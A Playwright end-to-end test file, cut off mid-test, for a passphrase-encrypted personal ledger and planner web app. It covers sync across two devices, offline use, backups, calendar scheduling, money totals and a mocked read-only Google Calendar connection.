import test, { after } from 'node:test'; import assert from 'node:assert/strict';
import http from 'node:http'; import { readFile } from 'node:fs/promises'; import path from 'node:path';
import { createRequire } from 'node:module'; import { fakeBackup } from './fake.mjs';
const { chromium } = createRequire(process.env.TOOLS + '/x.js')('playwright-core');
const ROOT = path.resolve(import.meta.dirname, '..'), PORT = 5173, URL_ = `http://localhost:${PORT}/ledger/`, OWNER = 'owner@example.com', PASS = 'copper lantern winter chess';
const TYPES = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.woff2': 'font/woff2', '.png': 'image/png', '.webmanifest': 'application/manifest+json' };
const server = http.createServer(async (q, s) => {
  let f = new URL(q.url, URL_).pathname.replace('/ledger/', ''); if (!f) f = 'index.html';
  try {
    let b = await readFile(path.join(ROOT, f));
    if (f === 'index.html') b = String(b).replace("connect-src 'self'", "connect-src 'self' http://127.0.0.1:9099 http://127.0.0.1:8080");
    if (f === 'config.js') b = `export const firebase={apiKey:'demo',projectId:'demo-ledger',appId:'x'};export const googleClientId='cid';export const emulator={auth:'http://127.0.0.1:9099',host:'127.0.0.1',port:8080};`;
    s.writeHead(200, { 'content-type': TYPES[path.extname(f)] || 'text/plain' }).end(b);
  } catch { s.writeHead(404).end(); }
}).listen(PORT);
const browser = await chromium.launch({ executablePath: '/usr/bin/google-chrome', args: ['--no-sandbox', '--no-proxy-server'] });
after(async () => { await browser.close(); server.close(); server.closeAllConnections(); });
const b64u = o => Buffer.from(JSON.stringify(o)).toString('base64url');
async function device(email = OWNER, opts = {}) {
  const ctx = await browser.newContext({ locale: 'en-GB', ...opts }), page = await ctx.newPage(), log = [];
  page.on('console', m => m.type() === 'error' && log.push(m.text())); page.on('pageerror', e => log.push('PAGE ' + e));
  // stands in for Google's sign-in page
  await ctx.route('https://accounts.google.com/**', r => {
    const u = new URL(r.request().url()).searchParams;
    if (u.get('response_type') === 'token') { opts.asked = u; return r.fulfill({ status: 302, headers: { location: u.get('redirect_uri') + '#state=' + (opts.badState || u.get('state')) + (opts.deny ? '&error=access_denied' : '&access_token=pass-123&token_type=Bearer&expires_in=3599&scope=' + encodeURIComponent(opts.scope || u.get('scope'))) } }); }
    const jwt = b64u({ alg: 'none', typ: 'JWT' }) + '.' + b64u({ iss: 'https://accounts.google.com', aud: 'cid', sub: 'g-' + email, email, email_verified: true, nonce: opts.badNonce || u.get('nonce') }) + '.';
    return r.fulfill({ status: 302, headers: { location: u.get('redirect_uri') + '#state=' + u.get('state') + '&id_token=' + jwt } });
  });
  await page.goto(URL_);
  return { ctx, page, log, signIn: () => page.click('text=Sign in with Google') };
}
const status = (p, s) => p.waitForSelector(`#status[data-state=${s}]`, { timeout: 15000 });
let pc, phone, code;
const say = async (p, t) => { await p.fill('#q', t); await p.keyboard.press('Enter'); };
test('first set-up: weak passphrase refused, code must be confirmed, entry syncs', async () => {
  pc = await device(); const p = pc.page; await pc.signIn();
  await p.fill('#p1', 'aaaaaaaaaaaaaaaaaa'); await p.fill('#p2', 'aaaaaaaaaaaaaaaaaa'); await p.click('text=Continue'); await p.waitForSelector('text=Too easy to guess');
  await p.fill('#p1', PASS); await p.fill('#p2', PASS); await p.click('text=Continue');
  code = await p.textContent('#code'); await p.fill('#last', '0000'); await p.click('text=I wrote it down'); await p.waitForSelector('text=does not match');
  await p.fill('#last', code.slice(-4)); await p.click('text=I wrote it down'); await status(p, 'synced');
  await p.fill('#q', 'pineapple secret'); await p.keyboard.press('Enter'); await p.waitForSelector('.it >> text=pineapple secret'); await status(p, 'synced');
  assert.equal(new URL(p.url()).hash, '');
});
test('the database holds nothing readable', async () => {
  const r = await fetch('http://127.0.0.1:8080/v1/projects/demo-ledger/databases/(default)/documents:runQuery', { method: 'POST', headers: { authorization: 'Bearer owner' }, body: JSON.stringify({ structuredQuery: { from: [{ collectionId: 'e', allDescendants: true }] } }) });
  const t = await r.text(); assert.match(t, /"e"/); assert.doesNotMatch(t, /pineapple|habits|Exercise|settings/);
});
test('nor does the copy on the device', async () => {
  const dump = await pc.page.evaluate(async () => { let out = ''; for (const { name, version } of await indexedDB.databases()) { const db = await new Promise(o => { const r = indexedDB.open(name, version); r.onsuccess = () => o(r.result); });
    for (const s of db.objectStoreNames) out += JSON.stringify(await new Promise(o => { const r = db.transaction(s).objectStore(s).getAll(); r.onsuccess = () => o(r.result); })); db.close(); } return out + JSON.stringify(localStorage); });
  assert.ok(dump.length > 500); assert.doesNotMatch(dump, /pineapple|copper lantern/);
});
test('phone: wrong passphrase refused, right one shows the entry, changes arrive both ways', async () => {
  const ph = await device(OWNER, { viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true }), p = ph.page; await ph.signIn();
  await p.fill('#p', 'not the right words'); await p.click('button.go'); await p.waitForSelector('text=That is not right');
  await p.fill('#p', PASS); await p.click('button.go'); await p.waitForSelector('.it >> text=pineapple secret');
  await p.fill('#q', 'from phone'); await p.click('#form .pri'); await pc.page.waitForSelector('.it >> text=from phone', { timeout: 15000 });
  assert.equal(await p.evaluate(() => document.documentElement.scrollWidth), 390);
  phone = ph;
});
test('offline: app opens, entry is kept, then syncs', async () => {
  const p = pc.page; await p.evaluate(() => navigator.serviceWorker.ready.then(() => 1)); for (let i = 0; i < 50 && !await p.evaluate(() => !!navigator.serviceWorker.controller); i++) await p.waitForTimeout(100); await pc.ctx.setOffline(true);
  await p.reload(); await p.waitForSelector('.it >> text=from phone', { timeout: 20000 });
  await p.fill('#q', 'typed offline'); await p.keyboard.press('Enter'); await p.waitForSelector('.it >> text=typed offline'); await status(p, 'waiting');
  await p.reload(); await p.waitForSelector('.it >> text=typed offline', { timeout: 20000 });
  await pc.ctx.setOffline(false); await status(p, 'synced');
});
test('both offline: money typed on each side is all kept', async () => {
  const a = pc.page, b = phone.page; await status(a, 'synced'); await status(b, 'synced');
  await pc.ctx.setOffline(true); await phone.ctx.setOffline(true);
  await say(a, '45 food pcone'); await say(a, '12 transport pctwo'); await say(b, '30 fun phoneone'); await say(b, '+5000 salary');
  await a.click('#wPlus'); await a.click('#wPlus'); await a.click('#wPlus'); await a.click('#chips button >> nth=0'); await b.click('#chips button >> nth=1');
  await status(a, 'waiting'); await status(b, 'waiting');
  await pc.ctx.setOffline(false); await phone.ctx.setOffline(false); await status(a, 'synced'); await status(b, 'synced');
  for (const p of [a, b]) {
    for (let i = 0; i < 100 && (await p.locator('#ents .ent').count() < 4 || await p.locator('#chips [aria-pressed=true]').count() < 2 || !(await p.textContent('#wCount')).startsWith('3 ')); i++) await p.waitForTimeout(100);
    assert.equal(await p.locator('#ents .ent').count(), 4); assert.equal(await p.textContent('#sOut'), '87'); assert.equal(await p.textContent('#sIn'), '5,000');
    assert.equal(await p.locator('#chips [aria-pressed=true]').count(), 2); assert.match(await p.textContent('#wCount'), /^3 /);
  }
});
test('a quick burst of edits loses nothing', async () => {
  const p = pc.page; await p.evaluate(() => { for (let i = 0; i < 12; i++) document.getElementById('wPlus').click(); });
  await status(p, 'synced'); assert.match(await p.textContent('#wCount'), /^15 /);
  for (let i = 0; i < 100 && !(await phone.page.textContent('#wCount')).startsWith('15 '); i++) await p.waitForTimeout(100); assert.match(await phone.page.textContent('#wCount'), /^15 /);
});
test('a backup comes in whole, on both devices, and copies back out the same', async () => {
  const p = pc.page, b = fakeBackup(); await pc.ctx.grantPermissions(['clipboard-read', 'clipboard-write']);
  await p.click('#gear'); await p.click('text=Bring in a backup'); await p.fill('#restoreText', '{"nope":1}'); await p.click('#restore'); await p.waitForSelector('text=not a full Ledger backup');
  await p.fill('#restoreText', JSON.stringify(b)); await p.click('#restore'); await p.waitForSelector('text=This backup holds'); await p.click('#restore'); await p.waitForSelector('text=match the backup');
  await status(p, 'synced');
  const out = async q => { await q.evaluate(() => { document.getElementById('backup').textContent = ''; navigator.clipboard.writeText = async t => { window.copied = t; }; document.getElementById('backup').click(); }); return JSON.parse(await q.evaluate(() => window.copied)); };
  const clean = x => { const { exported, ...r } = x; for (const l of Object.values(r.habitLog)) for (const d of Object.keys(l)) if (!l[d].length) delete l[d]; return r; };
  assert.deepEqual(clean(await out(p)), clean(b));
  for (let i = 0; i < 100 && await phone.page.locator('text=Water the plastic plant').count() === 0; i++) await p.waitForTimeout(100);
  await status(phone.page, 'synced'); assert.deepEqual(clean(await out(phone.page)), clean(b));
  await p.reload(); await status(p, 'synced'); assert.deepEqual(clean(await out(p)), clean(b)); assert.equal(await p.locator('text=pineapple secret').count(), 0);
});
test('lengths typed in the quick bar reach the day calendar, and no scroll bar shows', async () => {
  const p = pc.page, slot = n => p.locator('#timeline .slot', { hasText: n }); await p.click('nav [data-t=home]');
  await say(p, '14:00 longlift 2h'); assert.match(await p.textContent('#note'), /14:00 – 16:00/); await say(p, 'widework 9-17'); await say(p, '11:00 shortcall'); await say(p, 'fri 14-16 fridaything');
  const h = async n => (await slot(n).boundingBox()).height; assert.equal(Math.round(await h('longlift')), 87); assert.equal(Math.round(await h('widework')), 351); assert.equal(Math.round(await h('shortcall')), 22);
  assert.match(await slot('longlift').textContent(), /14:00 – 16:00/); assert.match(await p.locator('[data-task]', { hasText: 'widework' }).textContent(), /09:00 – 17:00/);
  assert.equal(await p.locator('.soon', { hasText: 'fridaything' }).count() + await slot('fridaything').count() > 0, true);
  assert.equal(await p.evaluate(() => innerWidth - document.documentElement.clientWidth), 0); await p.evaluate(() => scrollTo(0, 400)); assert.ok(await p.evaluate(() => scrollY) > 100); await p.evaluate(() => scrollTo(0, 0));
  if (process.env.SHOT) { await status(p, 'synced'); await p.screenshot({ path: process.env.SHOT, fullPage: true }); }
});
test('Your day: tap an hour to add, tap a task to change, move or delete it', async () => {
  for (const [d, tap] of [[pc, 'click'], [phone, 'tap']]) {
    const p = d.page, n = tap, sheet = p.locator('#slotSheet'), slot = t => p.locator('#timeline .slot', { hasText: t }); await p.click('nav [data-t=home]'); 
    const at = async h => { await p.evaluate(() => document.getElementById('timeline').scrollIntoView({ block: 'center' })); const r = await p.evaluate(() => { const b = document.getElementById('timeline'), q = b.getBoundingClientRect(); return { x: q.x + q.width - 20, y: q.y, first: +b.dataset.first }; }); return [r.x, r.y + 9 + (h - r.first) * 44 + 4]; };
    await (tap === 'tap' ? p.touchscreen.tap(...await at(12)) : p.mouse.click(...await at(12))); await sheet.waitFor();
    assert.equal(await sheet.locator('[type=time]').inputValue(), '12:00'); assert.equal(await p.locator('.slot.draft').count(), 1);
    await sheet.locator('.name').fill('tapped ' + n); await sheet.locator('select').first().selectOption('90'); assert.equal(Math.round((await p.locator('.slot.draft').boundingBox()).height), 65);
    if (process.env.SHOT) await p.screenshot({ path: `/tmp/sheet-${n}.png` });
    await (tap === 'tap' ? p.touchscreen.tap(...await at(13)) : p.mouse.click(...await at(13))); assert.equal(await sheet.locator('.name').inputValue(), 'tapped ' + n); assert.equal(await sheet.locator('[type=time]').inputValue(), '13:00');
    await sheet.locator('.pri').click(); assert.equal(await sheet.isHidden(), true); assert.match(await slot('tapped ' + n).textContent(), /13:00 – 14:30/); assert.equal(await p.locator('.slot.draft').count(), 0);
    await slot('tapped ' + n)[tap](); await sheet.locator('[type=time]').fill('10:00'); await sheet.locator('select').first().selectOption('180'); await sheet.locator('.pri').click(); assert.match(await slot('tapped ' + n).textContent(), /10:00 – 13:00/);
    await slot('tapped ' + n)[tap](); const day = await sheet.locator('[type=date]').inputValue(), next = new Date(day + 'T12:00'); next.setDate(next.getDate() + 1); const k = next.toLocaleDateString('sv');
    await sheet.locator('[type=date]').fill(k); await sheet.locator('.pri').click(); assert.equal(await slot('tapped ' + n).count(), 0);
    if (!await p.locator(`[data-day="${k}"]`).count()) await p.click('#nextWeek'); await p.click(`[data-day="${k}"]`); await slot('tapped ' + n)[tap](); await sheet.locator('text=Delete').click(); await sheet.locator('text=Confirm').click(); assert.equal(await slot('tapped ' + n).count(), 0);
    await p.click('#toNow'); const y = await p.evaluate(() => [...document.querySelectorAll('[data-day]')].map(b => b.dataset.day)); const past = y.filter(x => x < day).at(-1);
    if (past) { await p.click(`[data-day="${past}"]`); await p.mouse.click(...await at(12)); assert.equal(await sheet.isHidden(), true); await p.click('#toNow'); }
    await status(p, 'synced');
  }
});
test('Your day: a later turn of a repeating task changes the series and keeps its day', async () => {
  const p = phone.page, sheet = p.locator('#slotSheet'), slot = p.locator('#timeline .slot', { hasText: 'Weekly thing' }), day = n => { const d = new Date(); d.setHours(12, 0, 0, 0); d.setDate(d.getDate() + n); return d.toLocaleDateString('sv'); };
  const go = async n => { for (let i = 0; i < 3 && !await p.locator(`[data-day="${day(n)}"]`).count(); i++) await p.click('#nextWeek'); await p.click(`[data-day="${day(n)}"]`); };
  await go(9); await slot.tap(); await sheet.waitFor(); assert.equal(await sheet.locator('[type=date]').count(), 0); await sheet.locator('text=also counts for the next ones').waitFor();
  if (process.env.SHOT) await p.screenshot({ path: '/tmp/sheet-rep.png' });
  await sheet.locator('[type=time]').fill('16:00'); await sheet.locator('.pri').click(); assert.match(await slot.textContent(), /16:00/);
  await p.click('#toNow'); await go(2); assert.match(await slot.textContent(), /16:00/); await slot.tap(); assert.equal(await sheet.locator('[type=date]').inputValue(), day(2)); await sheet.locator('text=Close').click(); await p.click('#toNow'); await status(p, 'synced');
});
test('Your day: a tapped task can repeat, change its repeat and stop, and the quick bar can repeat too', async () => {
  const p = phone.page, sheet = p.locator('#slotSheet'), slot = n => p.locator('#timeline .slot', { hasText: n }), rep = sheet.locator('select').nth(1), day = n => { const d = new Date(); d.setHours(12, 0, 0, 0); d.setDate(d.getDate() + n); return d; }, key = d => d.toLocaleDateString('sv');
  const go = async n => { await p.click('#toNow').catch(() => {}); for (let i = 0; i < 3 && !await p.locator(`[data-day="${key(day(n))}"]`).count(); i++) await p.click('#nextWeek'); await p.click(`[data-day="${key(day(n))}"]`); };
  await go(1); await p.evaluate(() => document.getElementById('timeline').scrollIntoView({ block: 'center' })); const b = await p.locator('#timeline').boundingBox(); await p.touchscreen.tap(b.x + b.width - 20, b.y + 9 + 44 * 4 + 4); await sheet.waitFor();
  await sheet.locator('.name').fill('repeatable'); await rep.selectOption('week'); assert.match(await rep.locator('option:checked').textContent(), /^every /);
  const box = await sheet.boundingBox(), hs = []; for (const f of await sheet.locator('.two label > *').all()) { const q = await f.boundingBox(); hs.push(q.height); assert.ok(q.x >= box.x && q.x + q.width <= box.x + box.width); } assert.deepEqual([...new Set(hs)], [44]);
  if (process.env.SHOT) await p.screenshot({ path: '/tmp/sheet-new.png' });
  await sheet.locator('.pri').click(); await go(8); assert.equal(await slot('repeatable').count(), 1);
  await go(1); await slot('repeatable').tap(); assert.equal(await rep.inputValue(), 'keep'); await rep.selectOption('month'); await sheet.locator('.pri').click(); await go(8); assert.equal(await slot('repeatable').count(), 0);
  await go(1); await slot('repeatable').tap(); await rep.selectOption(''); await sheet.locator('.pri').click(); assert.equal(await slot('repeatable').count(), 1);
  const wd = ['sun', 'mon', 'tue', 'wed', 'thu', 'fri', 'sat'][day(1).getDay()]; await p.click('#toNow'); await say(p, `every ${wd} 18:00 quickrep 1h`); await go(8); assert.match(await slot('quickrep').textContent(), /18:00 – 19:00/); await p.click('#toNow'); await status(p, 'synced');
});
test('phone: the bottom bar is short, and sliding along it opens the tab under the finger', async () => {
  const p = phone.page, cdp = await phone.ctx.newCDPSession(p), touch = (type, x, y) => cdp.send('Input.dispatchTouchEvent', { type, touchPoints: x === undefined ? [] : [{ x, y }] });
  await p.evaluate(() => document.querySelector('.dock').style.setProperty('--sab', '34px')); const d = await p.locator('.dock').boundingBox(), n = await p.locator('nav').boundingBox(); assert.ok(d.height < 130, 'bar height ' + d.height);
  const X = i => n.x + n.width * (i + .5) / 5, y = n.y + n.height / 2, open = () => p.evaluate(() => [...document.querySelectorAll('main > section')].find(s => !s.hidden).id), scroll = await p.evaluate(() => scrollY);
  await touch('touchStart', X(0), y); for (let i = 1; i <= 12; i++) await touch('touchMove', X(i / 4), y - i); assert.equal(await open(), 'home'); assert.equal(await p.locator('nav .near').getAttribute('data-t'), 'learn'); await p.waitForTimeout(250);
  if (process.env.SHOT) await p.screenshot({ path: '/tmp/slide.png' });
  await touch('touchEnd'); assert.equal(await open(), 'learn'); assert.equal(await p.locator('nav.drag').count(), 0); assert.equal(await p.evaluate(() => document.querySelector('.lens').style.getPropertyValue('--i')), '3');
  await p.waitForTimeout(80); await p.tap('nav [data-t=money]'); assert.equal(await open(), 'money'); await p.click('#gear'); assert.equal(await p.locator('.lens.off').count(), 1); await p.tap('nav [data-t=home]'); assert.equal(await open(), 'home'); assert.equal(await p.locator('.lens.off').count(), 0);
  await pc.page.click('nav [data-t=work]'); assert.equal(await pc.page.locator('.lens').isVisible(), false); await pc.page.click('nav [data-t=home]');
});
test('Google Calendar: asks to read only, shows events, keeps them offline, sealed, and forgets them when switched off', async () => {
  const o = {}, d = await device(OWNER, o), p = d.page, calls = [], day = n => { const x = new Date(); x.setDate(x.getDate() + n); return x.toLocaleDateString('sv'); }; let mode = 'ok';
  await d.ctx.route('https://www.googleapis.com/**', r => {
    const q = r.request(), u = new URL(q.url()); if (q.method() === 'OPTIONS') return r.fulfill({ status: 204, headers: { 'access-control-allow-origin': '*', 'access-control-allow-headers': 'authorization' } });
    calls.push([q.method(), u.pathname, q.headers().authorization]); const json = (b, status = 200) => r.fulfill({ status, headers: { 'access-control-allow-origin': '*' }, json: b });
    if (mode === 'off') return json({ error: { code: 403, errors: [{ reason: 'accessNotConfigured' }] } }, 403); if (mode === 'expired') return json({}, 401);
    if (u.pathname.endsWith('/calendarList')) return json({ items: [{ id: 'me@x', summary: 'Mine' }, { id: 'b#fam@x', summary: 'Long', summaryOverride: 'Family <i>x</i>' }, { id: 'gone@x', summary: 'Gone' }] });
    if (u.pathname.includes('gone')) return json({}, 404);
    if (u.pathname.includes('fam')) return json({ items: [{ id: 'e3', summary: 'Holiday', start: { date: day(0) }, end: { date: day(1) } }] });
    return u.searchParams.get('pageToken') ? json({ items: [{ id: 'e2', status: 'cancelled', summary: 'Ghost', start: { dateTime: day(0) + 'T10:00:00' }, end: { dateTime: day(0) + 'T11:00:00' } }] })
      : json({ nextPageToken: 'n', items: [{ id: 'e1', summary: 'Dentist kiwi', htmlLink: 'https://calendar.google.com/e1', start: { dateTime: day(0) + 'T09:00:00' }, end: { dateTime: day(0) + 'T10:30:00' } }] });
  });
  await d.signIn(); await p.fill('#p', PASS); await p.keyboard.press('Enter'); await status(p, 'synced');
  const link = p.locator('#gcalNote button'), slot = p.locator('.slot.ev', { hasText: 'Dentist kiwi' });
  o.deny = true; await link.click(); await p.waitForSelector('#gcalNote >> text=did not give Ledger permission');
  o.deny = false; o.scope = 'https://www.googleapis.com/auth/calendar.events.readonly'; await link.click(); await p.waitForSelector('#gcalNote >> text=both boxes'); o.scope = null;
  o.badState = 'forged'; await link.click(); await status(p, 'synced'); await p.waitForTimeout(300); assert.equal(await p.evaluate(() => sessionStorage.length + location.hash.length), 0); assert.equal(calls.length, 0); o.badState = null;
  mode = 'off'; await link.click(); await p.waitForSelector('#gcalNote >> text=still switched off'); mode = 'ok'; await link.click(); await slot.waitFor(); await status(p, 'synced');
  assert.equal(o.asked.get('scope'), 'https://www.googleapis.com/auth/calendar.calendarlist.readonly https://www.googleapis.com/auth/calendar.events.readonly'); assert.equal(o.asked.get('login_hint'), OWNER);
  assert.ok(calls.every(c => c[0] === 'GET' && c[1].startsWith('/calendar/v3/') && c[2] === 'Bearer pass-123')); assert.equal(await p.evaluate(() => location.hash), '');
  assert.match(await slot.textContent(), /09:00 – 10:30/); assert.equal(await p.textContent('#allDay'), 'Holiday'); assert.match(await p.textContent('#gcalNote'), /updated \d\d:\d\d\. 1 could not be read/); assert.equal(await p.locator('.slot', { hasText: 'Ghost' }).count(), 0);
  if (process.env.SHOT) await p.screenshot({ path: '/tmp/cal.png', fullPage: true });
  await p.click('#gear'); assert.equal(await p.locator('#calList .g').nth(1).textContent(), 'Family <i>x</i>'); await p.locator('#calList input').nth(1).uncheck(); await p.click('nav [data-t=home]'); assert.equal(await p.textContent('#allDay'), ''); await status(p, 'synced');
  const kept = () => p.evaluate(() => new Promise(ok => { const r = indexedDB.open('ledger-device'); r.onsuccess = () => { const q = r.result.transaction('k').objectStore('k').get('calendar'); q.onsuccess = () => { r.result.close(); ok(q.result || null); }; }; })); assert.ok((await kept()).length > 100); assert.doesNotMatch(await kept(), /kiwi/);
  // the hour is over: the events stay, with a Refresh; offline too
  await p.evaluate(() => sessionStorage.clear()); await d.ctx.setOffline(true); await p.reload(); await slot.waitFor(); await link.filter({ hasText: 'Refresh' }).click(); await p.waitForSelector('#note >> text=No connection'); await d.ctx.setOffline(false);
  await link.filter({ hasText: 'Refresh' }).click(); await p.waitForFunction(() => sessionStorage.length === 1); await slot.waitFor(); await p.waitForFunction(() => !document.querySelector('#gcalNote button'));
  await slot.click(); await p.click('#evSheet >> text=Add to tasks'); assert.equal(await slot.count(), 0); await status(p, 'synced'); await phone.page.locator('[data-task]', { hasText: 'Dentist kiwi' }).waitFor(); assert.match(await phone.page.textContent('#gcalNote'), /Connect Google Calendar/);
  await p.click('#gear'); await p.click('#segCal [data-v=off]'); assert.equal(await kept(), null); assert.equal(await p.evaluate(() => sessionStorage.length), 0); await status(p, 'synced');
  assert.deepEqual(d.log.filter(x => !/40[134]|ERR_INTERNET|Failed to load|offline|cleardot\.gif/i.test(x)), []); await d.ctx.close();
});
test('an entry can be corrected, and a monthly limit opens to the entries it adds up', async () => {
  const p = pc.page; await p.click('[data-t=money]'); await say(p, '45 home lamp typo');
  const row = t => p.locator('#ents .ent', { hasText: t });
  await row('lamp typo').locator('.mid').click();
  await p.fill('#ents input[name=note]', 'desk lamp'); await p.fill('#ents input[name=amt]', 'abc'); await p.click('#ents .edit button.go');
  await p.waitForSelector('#note >> text=Check the amount');
  await p.fill('#ents input[name=amt]', '54,5'); await p.keyboard.press('Enter');
  await row('desk lamp').waitFor(); assert.match(await row('desk lamp').locator('b').textContent(), /54\.5/); await status(p, 'synced');
  const home = p.locator('#limits button[data-cat=home]');
  await home.click(); assert.equal(await home.getAttribute('aria-expanded'), 'true');
  const sum = async () => (await p.locator('#limits .limlist .ent b').allTextContents()).reduce((t, x) => t + Number(x.replace('−', '-').replace(/[^0-9.-]/g, '')), 0);
  const shown = async () => Number((await home.textContent()).split('/')[0].replace(/[^0-9.]/g, ''));
  assert.ok(Math.abs(await sum() - await shown()) < 1);
  // edited from under the limit, and moved to last month
  const inLim = p.locator('#limits .limlist .ent', { hasText: 'desk lamp' }), before = await shown();
  await inLim.locator('.mid').click();
  const now = new Date(), last = new Date(now.getFullYear(), now.getMonth() - 1, 15), key = last.getFullYear() + '-' + String(last.getMonth() + 1).padStart(2, '0');
  await p.fill('#limits input[name=date]', key + '-15'); await p.click('#limits .edit button.go');
  await p.waitForSelector('#note >> text=moved to'); assert.equal(await inLim.count(), 0); assert.ok(Math.abs(before - await shown() - 54.5) < 1);
  await status(p, 'synced'); await p.reload(); await p.waitForSelector('#ents .ent', { state: 'attached' });
  await p.click('[data-t=money]'); await p.selectOption('#month', key); assert.equal(await row('desk lamp').count(), 1);
  await p.selectOption('#month', { index: 0 }); assert.equal(await row('desk lamp').count(), 0);
  // the other device sees one copy, in the right month; then the layout on a phone
  const q = phone.page; await q.click('[data-t=money]'); await q.selectOption('#month', key); await q.locator('#ents .ent', { hasText: 'desk lamp' }).waitFor({ timeout: 15000 });
  await q.locator('#limits button[data-cat=home]').click(); await q.locator('#limits .limlist .ent', { hasText: 'desk lamp' }).locator('.mid').click();
  assert.equal(await q.evaluate(() => document.documentElement.scrollWidth), 390);
  if (process.env.SHOT) await q.locator('#limits').screenshot({ path: process.env.SHOT });
});
test('Left counts every RON account that is not savings, so a transfer between them changes nothing', async () => {
  const p = pc.page; await p.click('nav [data-t=money]'); await p.selectOption('#month', { index: 0 });
  const num = async id => Number((await p.textContent(id)).replace('−', '-').replace(/[^0-9.-]/g, '')), bridge = () => p.getAttribute('#water', 'aria-label'), cents = v => Math.round(v * 100);
  const account = async (name, cur, bal) => { await p.click('#segMoney [data-v=accounts]'); await p.locator('#acName').evaluate(e => { const d = e.closest('details'); if (d) d.open = true; }); await p.fill('#acName', name); await p.selectOption('#acKind', 'bank'); await p.selectOption('#acCur', cur); await p.fill('#acBal', String(bal)); await p.press('#acBal', 'Enter'); await p.click('#segMoney [data-v=month]'); };
  const start = await num('#sLeft');
  await account('Second', 'RON', 100); assert.equal(cents(await num('#sLeft')), cents(start + 100));
  const before = await num('#sLeft'), spent = await num('#sOut'), got = await num('#sIn');
  // everything in the default account moves out of it: the total must not turn into 0
  await say(p, '5000 fakebank > second');
  assert.equal(await num('#sLeft'), before); assert.equal(await num('#sOut'), spent); assert.equal(await num('#sIn'), got); assert.doesNotMatch(await bridge(), /exchange/);
  assert.ok(await p.locator('#ents .moved', { hasText: 'Fakebank → Second' }).count() >= 1);
  await say(p, '20 food second'); assert.equal(cents(await num('#sLeft')), cents(before - 20)); assert.equal(cents(await num('#sOut')), cents(spent + 20));
  const sum = async () => (await bridge()).replace(' RON', '').split(', ').map(x => Number(x.split(' ').at(-1).replace(/,/g, '')));
  const bars = await sum(); assert.match(await bridge(), /^start /); assert.match(await p.textContent('#mFlow'), /in 2 accounts/);
  assert.ok(Math.abs(bars.at(-1) - await num('#sLeft')) < 1);
  // another currency is not added to the RON total, it is named beside it
  await account('Travel', 'EUR', 40); assert.equal(cents(await num('#sLeft')), cents(before - 20)); assert.match(await p.textContent('#mFlow'), /Also 340 MDL, 40 EUR, not in this total/);
  await say(p, '50 ron > 10 eur travel'); assert.equal(cents(await num('#sLeft')), cents(before - 70)); assert.match(await bridge(), /exchange 50/); assert.match(await p.textContent('#mFlow'), /Also 340 MDL, 50 EUR/);
  await p.click('nav [data-t=home]'); const tile = p.locator('#tiles button', { hasText: 'Money left' }); assert.match(await tile.textContent(), /RON in 2 accounts · \+340 MDL · \+50 EUR/);
  assert.equal(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth), true);
  if (process.env.SHOT) { await p.setViewportSize({ width: 390, height: 844 }); await p.screenshot({ path: '/tmp/left-home.png' }); await p.click('nav [data-t=money]'); await p.screenshot({ path: '/tmp/left-money.png' }); await p.setViewportSize({ width: 1280, height: 720 }); }
  await status(p, 'synced');
});
test('projects: an old next step becomes a task, waiting is never late, and project tasks reach Today', async () => {
  const p = phone.page, card = n => p.locator('#pipes .proj', { has: p.locator('h3', { hasText: n }) }), today = () => p.locator('#tasks [data-task]');
  const d = n => { const x = new Date(Date.now() + n * 864e5); return [x.getFullYear(), String(x.getMonth() + 1).padStart(2, '0'), String(x.getDate()).padStart(2, '0')].join('-'); };
  // saved the old way, with a next step and a passed deadline
  await p.click('#gear'); await p.click('text=Bring in a backup');
  const b = fakeBackup(); b.items['p-' + Date.now().toString(36) + 'zz01'] = { name: 'Thesis', next: 'Fix tables', due: d(-3), stage: 'Waiting' };
  b.items['p-' + Date.now().toString(36) + 'zz02'] = { name: 'Old idea', next: '', due: '', stage: 'Idea' };
  await p.fill('#restoreText', JSON.stringify(b)); await p.click('#restore'); await p.waitForSelector('text=This backup holds'); await p.click('#restore'); await p.waitForSelector('text=match the backup'); await status(p, 'synced');
  await p.click('nav [data-t=work]'); await card('Thesis').locator('[data-step]', { hasText: 'Fix tables' }).waitFor(); assert.equal(await card('Thesis').locator('text=Next:').count(), 0);
  assert.equal(await card('Old idea').locator('select').inputValue(), 'Active');
  assert.doesNotMatch(await card('Thesis').textContent(), /late/);
  await p.click('nav [data-t=home]'); assert.equal(await today().filter({ hasText: 'Fix tables' }).count(), 0); assert.equal(await today().filter({ hasText: 'Buy lemons' }).count(), 0);
  assert.equal(await p.locator('#focus', { hasText: 'Thesis' }).count(), 0);
  // what it waits for, typed on the card; on the check date it asks for a follow up
  await p.click('nav [data-t=work]'); await card('Thesis').locator('.wait').click();
  await card('Thesis').locator('input[aria-label^="Waiting for"]').fill('feedback'); await card('Thesis').locator('input[aria-label^="Check back"]').fill(d(0)); await card('Thesis').locator('.link').click();
  assert.match(await card('Thesis').locator('.wait').textContent(), /Follow up: feedback/);
  await p.click('nav [data-t=home]'); await p.locator('#focus', { hasText: 'Thesis: feedback' }).waitFor({ timeout: 3000 });
  // added on the card and from the quick bar; "Today" puts it on the day, ticking there shows in the project
  await p.click('nav [data-t=work]'); await card('Thesis').locator('.step-add input').fill('Write conclusion'); await p.keyboard.press('Enter'); await card('Thesis').locator('[data-step]', { hasText: 'Write conclusion' }).waitFor();
  assert.equal(await p.evaluate(() => document.activeElement.getAttribute('aria-label')), 'New task for Thesis');
  await say(p, 'thesis: email supervisor'); assert.match(await p.textContent('#note'), /Task added to Thesis/); await card('Thesis').locator('[data-step]', { hasText: 'email supervisor' }).waitFor();
  await say(p, 'thesis: tomorrow 10:00 print'); assert.match(await p.textContent('#note'), /to Thesis for tomorrow at 10:00/);
  await card('Thesis').locator('[aria-label="Put on Today: Write conclusion"]').click();
  await p.click('nav [data-t=home]'); const row = p.locator('#tasks .it', { hasText: 'Write conclusion' }); assert.match(await row.textContent(), /Thesis/); assert.equal(await today().filter({ hasText: 'email supervisor' }).count(), 0);
  await row.locator('input[type=checkbox]').check(); await p.click('nav [data-t=work]'); await card('Thesis').locator('summary').click(); assert.equal(await card('Thesis').locator('details input:checked').count(), 1);
  // an everyday task can be moved into a project from Today
  await p.click('nav [data-t=home]'); await today().filter({ hasText: 'Water the plastic plant' }).click();
  await p.selectOption('#tasks select[aria-label^="Project for"]', { label: 'Old idea' }); await p.click('nav [data-t=work]'); await card('Old idea').locator('[data-step]', { hasText: 'plastic plant' }).waitFor();
  // edit on the screen: a task's name, then the project's status and name
